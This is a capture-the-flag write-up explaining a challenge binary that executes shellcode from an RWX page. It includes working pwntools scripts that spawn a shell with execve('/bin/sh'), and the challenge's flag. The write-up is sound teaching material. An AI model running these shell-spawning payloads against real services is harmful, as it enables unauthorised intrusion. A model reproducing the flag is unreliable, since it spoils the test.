---
title: byoc
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  "Bring your own code." The binary hands you an RWX mapping and jumps into it. There is no memory-corruption puzzle: the challenge is to write shellcode the program will execute immediately.
summary: N0v4CTF 2026 · RWX mapping, shellcode runs as handed over
solver: w6rst
files:
  - byoc
  - chall.c
checksec:
  relro: Full
  canary: false
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

## 1. Initial Analysis

<div class="code">
<pre><code><span class="c">#include &lt;sys/mman.h&gt;</span>
<span class="c">#include &lt;unistd.h&gt;</span>
<!-- -->
<span class="k">int</span> main(<span class="k">void</span>) {
    <span class="k">void</span> *code = mmap(<span class="k">NULL</span>, <span class="n">200</span>, PROT_READ | PROT_WRITE | PROT_EXEC,
                      MAP_PRIVATE | MAP_ANONYMOUS, -<span class="n">1</span>, <span class="n">0</span>);
<!-- -->
    write(STDOUT_FILENO, <span class="s">"&gt; "</span>, <span class="n">2</span>);
    read(STDIN_FILENO, code, <span class="n">200</span>);
    ((<span class="k">void</span> (*)(<span class="k">void</span>))code)();
}</code></pre>
</div>

The disassembly matches the source: one `mmap`, one `write` of the prompt, one
`read` of at most 200 bytes, then an indirect call to the buffer.

## 2. Program Analysis

Three properties make this a pure shellcode challenge:

* The page is `PROT_READ | PROT_WRITE | PROT_EXEC`, so no `mprotect` trick or
  ROP is needed.
* `read(0, code, 200)` is binary-safe. Unlike `fgets`, a `0x00` byte is stored
  normally, and unlike `gets`, there is no newline handling. Any shellcode
  bytes are fine.
* Only 200 bytes are accepted. If you send fewer, the rest of the anonymous
  mapping stays zero-filled, so trailing bytes decode as harmless
  `add [rax], al` as long as execution never falls through into them.

`mmap` failing is not checked, but that does not affect the exploit.

## 3. Vulnerability Analysis

There is no classic vulnerability. The program deliberately calls
attacker-supplied data. The "vulnerability" is the missing separation between
data and code: the process takes bytes from the network, marks them
executable, and calls them.

## 4. Exploitation Strategy

Send `execve("/bin/sh", NULL, NULL)` and interact with the resulting shell.
pwntools' `shellcraft.sh()` fits comfortably in the 200-byte budget and avoids
null bytes, which matters only if a length-limited `strcpy` were involved — it
is not, but clean shellcode is still convenient.

If the flag file were readable directly, an `open`/`read`/`write` payload also
fits, but a shell is simpler and lets you explore the container.

## 5. Exploit Development

The payload is a single `send` of the assembled shellcode. Nothing must follow
it in the same packet: the program performs exactly one `read`, and appending
`cat flag.txt` to the shellcode would turn that text into instructions.

<div class="code">
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
context.arch = <span class="s">'amd64'</span>
<!-- -->
io = process(<span class="s">'./byoc'</span>)
io.recvuntil(b<span class="s">'&gt; '</span>)
io.send(asm(shellcraft.sh()))
io.interactive()</code></pre>
</div>

Against the remote service the same two lines follow `remote(host, port)`.

## 6. Final Exploit

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], sys.argv[<span class="n">2</span>], *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./byoc'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'debug'</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># Lib-C library, can use pwninit/patchelf to patch binary</span>
<span class="c"># libc = ELF("./libc.so.6")</span>
<span class="c"># ld = ELF("./ld-2.27.so")</span>
<!-- -->
offset = <span class="n">72</span>
<!-- -->
io = start()
<!-- -->
io.send(asm(shellcraft.sh()))
<!-- -->
io.interactive()
<span class="c">#NVR{br1ng_y0ur_0wn_c0d3_t0_sh3ll}</span></code></pre>
</div>

## 7. Conclusion

A direct illustration of the W^X principle. The binary grants write, read and
execute on the same page, then calls it. Any shellcode works, the only
constraints being the 200-byte limit and the fact that the program performs a
single read before jumping. The one operational trap is sending commands in
the same packet as the shellcode: they become part of the instruction stream,
so send them only after the shell is up.

## Related

- [[Stack Overflow Basics]]
- [[Pwn-Index]]
